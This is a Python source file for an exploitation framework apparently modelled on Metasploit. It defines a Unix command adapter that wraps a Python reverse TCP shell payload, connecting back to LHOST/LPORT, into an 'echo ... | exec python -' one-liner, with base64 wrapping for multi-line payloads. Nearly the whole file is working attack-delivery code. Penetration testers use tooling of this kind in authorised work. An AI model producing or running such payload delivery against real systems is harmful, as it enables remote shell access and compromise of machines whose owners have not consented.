import shlex
from collections.abc import Sequence

from extension.payload.python.base import PythonPayload
from libs.arch import ARCH_CMD
from libs.platform import (
    PLATFORM_LINUX,
    PLATFORM_UNIX,
)
from terasploit.module.payload import (
    ADAPTER,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload, PythonPayload):
    """Cmd/unix adapter that executes a Python payload via echo | python."""

    NAME: str = "Python Exec (cmd/unix)"
    DESCRIPTION: str = "Execute a Python payload from a Unix shell command."
    AUTHOR: Sequence = ["Spencer McIntyre", "4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        ["MSF", "modules/payloads/adapters/cmd/unix/python.rb"],
    ]
    PAYLOAD_TYPE: str = ADAPTER
    HANDLER: object = PayloadHandler.ReverseTCP
    WRAPPED_PAYLOAD_PATH = "modules.payload.singles.python.shell_reverse_tcp"
    ARCH: Sequence = [ARCH_CMD]
    PLATFORM: Sequence = [PLATFORM_UNIX, PLATFORM_LINUX]
    OPTIONS: Sequence = ["LHOST", "LPORT", "BADCHARS"]

    def compatible(self, cached_size):
        """Return the wrapped payload."""
        return not cached_size >= 120_000

    def generate(self, ctx):
        """Generate the wrapped Python payload."""
        python_source = self.get_wrapped_payload(ctx).generate(ctx)
        if not self.compatible(len(python_source)):
            raise ValueError(f"Wrapped payload is {len(python_source)} bytes - exceeds the 120,000-byte limit.")
        if "\n" in python_source:
            ctx.info("Payload contains newlines - wrapping in base64-exec stub.")
            python_source = self.create_exec_stub(python_source)

        return f"echo {shlex.quote(python_source)} | exec $(which python || which python3 || which python2) -".encode()
